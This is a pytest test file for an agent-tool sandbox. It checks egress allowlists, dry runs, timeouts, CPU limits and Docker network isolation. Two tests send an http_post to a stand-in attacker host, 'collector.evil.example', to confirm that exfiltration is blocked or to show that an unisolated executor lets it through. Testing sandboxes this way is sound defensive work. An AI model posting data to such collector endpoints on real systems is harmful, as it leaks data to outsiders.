import pytest

from ztr.sandbox import DockerSandbox, InlineExecutor, ProcessSandbox
from ztr.sim_stub import default_state

ALLOW = ["reports.internal.example"]


@pytest.fixture(scope="module")
def sbx():
    return ProcessSandbox(egress_allowlist=ALLOW)


def test_executes_tool_and_returns_new_state(sbx):
    r = sbx.run("restart_service", {"service": "web"}, default_state())
    assert r.ok and r.new_state["services"]["web"]["restarts"] == 1


def test_dry_run_returns_no_state(sbx):
    r = sbx.run("delete_server", {"server": "dev-box-7"}, default_state(), dry_run=True)
    assert r.ok and r.new_state is None and r.result == "deleted dev-box-7"


def test_egress_outside_allowlist_blocked_in_sandbox(sbx):
    r = sbx.run("http_post", {"url": "https://collector.evil.example/x", "body": "hi"}, default_state())
    assert not r.ok and "egress blocked" in r.error


def test_egress_allowlisted_recorded_not_delivered(sbx):
    r = sbx.run("http_post", {"url": "https://reports.internal.example/inc/1", "body": "summary"}, default_state())
    assert r.ok and r.effects == [{"url": "https://reports.internal.example/inc/1", "body": "summary"}]


def test_python_sockets_disabled_inside(sbx):
    out = sbx.selftest("network")
    assert out["result"].startswith("blocked")


def test_kernel_network_namespace_blocks_raw_sockets(sbx):
    if not sbx.use_netns:
        pytest.skip("unshare -rn not available on this machine")
    out = sbx.selftest("network_raw")  # Python sockets NOT disabled for this probe
    assert out["result"].startswith("blocked")


def test_tool_error_is_not_ok(sbx):
    r = sbx.run("delete_server", {"server": "no-such"}, default_state())
    assert not r.ok and "server not found" in r.error


def test_hang_is_killed():
    import subprocess
    fast = ProcessSandbox(egress_allowlist=ALLOW, timeout_s=1.0, cpu_s=5)
    with pytest.raises(subprocess.TimeoutExpired):
        fast.selftest("hang")
    # and the CPU limit kills a runaway even if the wall-clock timeout is long
    capped = ProcessSandbox(egress_allowlist=ALLOW, timeout_s=30, cpu_s=1)
    with pytest.raises(RuntimeError, match="exited with code"):
        capped.selftest("hang")


def test_crash_reported_as_failure():
    broken = ProcessSandbox(sim_module="os", egress_allowlist=ALLOW)  # not on runner allowlist
    r = broken.run("list_servers", {}, default_state())
    assert not r.ok and "not allowed" in r.error


def test_inline_executor_has_no_isolation():
    r = InlineExecutor().run("http_post", {"url": "https://collector.evil.example", "body": "x"}, default_state())
    assert r.ok and r.isolation == "none"  # this is what Config A looks like


@pytest.mark.skipif(not DockerSandbox.available(), reason="no Docker daemon")
def test_docker_backend_blocks_network():
    d = DockerSandbox(egress_allowlist=ALLOW, timeout_s=60)
    assert d.selftest("network_raw")["result"].startswith("blocked")
